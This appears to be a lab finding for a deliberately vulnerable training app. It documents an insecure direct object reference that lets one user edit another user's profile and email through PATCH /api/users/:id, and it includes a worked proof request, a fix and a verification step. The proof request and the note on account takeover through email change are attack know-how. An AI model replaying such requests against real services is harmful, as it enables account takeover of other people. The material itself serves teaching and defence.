# IDOR-2 · Edit someone else's profile

| | |
|---|---|
| Type | Horizontal, write |
| Endpoint | `PATCH /api/users/:id` |
| Code | `backend/src/routes/users.ts`, route marked `IDOR-2` |
| Impact | Change another user's bio, display name, privacy, subscription price or **email**. On a site with passwords, changing the email is a common first step to account takeover through "forgot password" |

## How to find it
1. As `eve` (the default user), open **Settings** and click **Save** with a proxy (Burp, ZAP or the browser dev tools) running.
2. The request is `PATCH /api/users/6`. 6 is eve's own ID.
3. Replay it with `/api/users/2` (mia).

## Proof
```http
PATCH /api/users/2 HTTP/1.1
Cookie: sb_session=<eve's sb_session cookie, or none: eve is the default>
Content-Type: application/json

{"bio":"hacked by eve","email":"eve+mia@shutterbox.test"}

HTTP/1.1 200 OK
{"id":2,"username":"mia","email":"eve+mia@shutterbox.test","bio":"hacked by eve", ...}
```

## Fix
Never trust an owner ID from the client. Either compare it with the session, or drop it from the URL entirely (`PATCH /api/users/me`):
```ts
if (id !== me(req).id) throw forbidden("You can only edit your own profile");
```

## Verify
In secure mode the same request returns `403 {"error":"You can only edit your own profile"}`.
